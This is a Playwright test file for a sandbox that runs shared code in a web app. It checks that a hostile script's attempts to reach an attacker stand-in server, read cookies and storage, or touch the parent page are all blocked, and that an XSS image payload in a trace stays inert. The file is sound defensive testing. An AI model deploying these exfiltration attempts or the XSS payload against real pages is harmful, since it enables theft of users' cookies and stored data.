import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, type Page, test } from "@playwright/test";
import { run } from "badluck";
import { allFaults, quorum } from "../test/fixtures/quorum.ts";
import { debuggerOf, dropFile, linkWith, walSource } from "./helpers.ts";

// Chrome keeps sandboxed pages away from servers on this machine, such as the one below. A real
// attacker's server is elsewhere, so that protection must not be what makes these tests pass.
test.use({
  launchOptions: {
    args: ["--disable-features=LocalNetworkAccessChecks,LocalNetworkAccessChecksWebSockets"],
  },
});

/** Stands for an attacker's server. Counts every connection that reaches it. */
let server: Server;
let attacker: string;
let reached: string[] = [];
test.beforeAll(async () => {
  server = createServer((request, response) => {
    reached.push(request.url!);
    response.setHeader("Access-Control-Allow-Origin", "*");
    response.setHeader("Content-Type", "text/javascript");
    response.end("self.stolen = true;");
  });
  server.on("upgrade", (request, socket) => {
    reached.push(request.url!);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  attacker = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
test.afterAll(() => server.close());
test.beforeEach(() => {
  reached = [];
});

/** Tries every way out it can think of and writes down how each one ended. */
const hostile = (to: string, site: string) => `
const g = globalThis as any;
g.report = {};
const attempt = async (name: string, act: () => unknown) => {
  try { g.report[name] = "GOT THROUGH: " + String(await act()); }
  catch (error) { g.report[name] = "blocked: " + String(error); }
};
const settle = (target: any, good: string, bad: string) => new Promise((resolve, reject) => {
  target["on" + good] = () => resolve(good);
  target["on" + bad] = () => reject(new Error(bad));
  setTimeout(() => reject(new Error("silence")), 1500);
});
g.finished = Promise.all([
  attempt("fetch", () => fetch("${to}/fetch")),
  attempt("fetch without cors", () => fetch("${to}/nocors", { mode: "no-cors" })),
  attempt("fetch from the site", () => fetch("${site}index.html").then((r) => r.text())),
  attempt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "${to}/xhr", false); x.send(); return x.status; }),
  attempt("websocket", () => settle(new WebSocket("${to.replace("http", "ws")}/ws"), "open", "error")),
  attempt("event source", () => settle(new EventSource("${to}/events"), "open", "error")),
  attempt("importScripts", () => g.importScripts("${to}/script")),
  attempt("import()", () => (0, eval)('import("${to}/module")')),
  attempt("eval", () => (0, eval)("1 + 1")),
  attempt("worker from there", () => settle(new Worker("${to}/worker"), "message", "error")),
  attempt("worker from a blob", () => settle(new Worker(URL.createObjectURL(new Blob([
    "fetch('${to}/nested').then(() => postMessage(1), () => { throw 1 })"
  ]))), "message", "error")),
  attempt("local storage", () => g.localStorage.getItem("secret")),
  attempt("indexed db", () => settle(indexedDB.open("x"), "success", "error")),
  attempt("caches", () => caches.keys()),
  attempt("cookies", () => g.cookieStore.getAll().then((c: any) => { if (!c.length) throw new Error("none"); return c; })),
  attempt("document", () => g.document.title),
  attempt("parent", () => g.parent.document.title),
]);
new BroadcastChannel("page").postMessage("hello");
`;

async function reportOf(page: Page): Promise<Record<string, string>> {
  // Without the policy the program can start workers of its own. The first one is ours.
  await expect.poll(() => page.workers().length).toBeGreaterThan(0);
  return page.workers()[0]!.evaluate(async () => {
    const g = globalThis as unknown as { finished: Promise<void>; report: Record<string, string> };
    await g.finished;
    return g.report;
  });
}

/** Leaves something worth stealing, then opens a link the way a stranger would. */
async function openWithSecrets(page: Page, link: string): Promise<void> {
  await page.goto("./fonts-licence.txt");
  await page.evaluate(() => {
    // biome-ignore lint/suspicious/noDocumentCookie: exactly what an attacker would be after
    document.cookie = "secret=1";
    localStorage.setItem("secret", "42");
  });
  await page.goto(link);
  await page.evaluate(() => {
    const channel = new BroadcastChannel("page");
    (window as unknown as { heard: number }).heard = 0;
    channel.onmessage = () => (window as unknown as { heard: number }).heard++;
  });
}

test("hostile code cannot reach the network, storage or the page", async ({ page, baseURL }) => {
  await openWithSecrets(page, await linkWith(hostile(attacker, baseURL!) + walSource("broken.ts")));

  // Opening the link must not run anything, however long one looks at it.
  await expect(page.getByRole("note")).toContainText("It has not run");
  await page.waitForTimeout(500);
  expect(page.workers()).toHaveLength(0);
  expect(page.frames()).toHaveLength(1);

  await page.getByRole("button", { name: "Run the shared plan" }).click();
  const report = await reportOf(page);
  expect(Object.keys(report).length).toBeGreaterThanOrEqual(17);
  for (const [way, result] of Object.entries(report)) expect(result, way).toMatch(/^blocked: /);
  expect(reached).toEqual([]);
  expect(await page.evaluate(() => (window as unknown as { heard: number }).heard)).toBe(0);
  const frame = page.frames()[1]!;
  expect(await frame.evaluate(() => self.origin)).toBe("null");
});

test("the same code does get through without the policy, so the test above means something", async ({
  page,
  baseURL,
}) => {
  await page.route("**/sandbox.html", async (route) => {
    const response = await route.fetch();
    const body = (await response.text()).replace(/<meta http-equiv="Content-Security.*?>/, "");
    await route.fulfill({ response, body });
  });
  await openWithSecrets(page, await linkWith(hostile(attacker, baseURL!) + walSource("broken.ts")));
  await page.getByRole("button", { name: "Run the shared plan" }).click();
  const report = await reportOf(page);
  for (const way of ["fetch", "fetch without cors", "xhr", "importScripts", "eval"]) {
    expect(report[way], way).toMatch(/^GOT THROUGH/);
  }
  expect(reached.length).toBeGreaterThan(4);
  // Having no origin is a second line of defence, and holds without the policy.
  for (const way of ["local storage", "indexed db", "caches", "document", "parent"]) {
    expect(report[way], way).toMatch(/^blocked: /);
  }
});

test("a loop that never ends leaves the page alive and can be stopped", async ({ page }) => {
  const loop = walSource("broken.ts").replace("env.onMessage", "while (true) {}\n  env.onMessage");
  await page.goto(await linkWith(loop));
  await page.getByRole("button", { name: "Search" }).click();
  await expect.poll(() => page.workers().length).toBe(1);
  await page.waitForTimeout(300);
  await page.getByLabel("Seed").fill("7");
  await page.getByRole("button", { name: "Stop" }).click();
  await expect(page.getByRole("button", { name: "Search" })).toBeVisible();
  await expect.poll(() => page.workers().length).toBe(0);
});

test("a loop that nobody stops is stopped", async ({ page }) => {
  const loop = walSource("broken.ts").replace("env.onMessage", "while (true) {}\n  env.onMessage");
  await page.goto(await linkWith(loop));
  await page.getByRole("button", { name: "Run the shared plan" }).click();
  await expect(page.getByRole("alert")).toContainText("without progress", { timeout: 15_000 });
  await expect.poll(() => page.workers().length).toBe(0);
});

test("a flood of messages is cut off", async ({ page }) => {
  const flood = `for (let i = 0; i < 1e5; i++) (globalThis as any).postMessage("{}");\n`;
  await page.goto(await linkWith(flood + walSource("broken.ts")));
  await page.getByRole("button", { name: "Run the shared plan" }).click();
  await expect(page.getByRole("alert")).toContainText("too many messages");
});

test("forged reports are refused", async ({ page }) => {
  const forged = `(globalThis as any).postMessage(JSON.stringify({ type: "trace", job: 2, trace: { version: 1 } }));
(globalThis as any).postMessage(JSON.stringify({ type: "trace", job: 1, trace: { version: 1 } }));\n`;
  await page.goto(await linkWith(forged + walSource("broken.ts")));
  await page.getByRole("button", { name: "Run the shared plan" }).click();
  await expect(page.getByRole("alert")).toContainText("unreadable");
});

test("markup in a trace stays text", async ({ page }) => {
  const evil = `<img src=x onerror="window.pwned=1">`;
  const trace = await run(quorum, allFaults);
  const text = JSON.stringify(trace)
    .replaceAll('"alive"', JSON.stringify(evil))
    .replaceAll('"n4"', JSON.stringify(evil));
  await page.goto("./#/case");
  await dropFile(page, `${evil}.json`, text);
  await expect(debuggerOf(page)).toBeVisible();
  await expect(page.locator(".node")).toHaveCount(5);
  await expect(page.locator("main img, main script")).toHaveCount(0);
  await expect(page.locator(".lane-names")).toContainText("<img src=x");
  expect(await page.evaluate(() => "pwned" in window)).toBe(false);
});
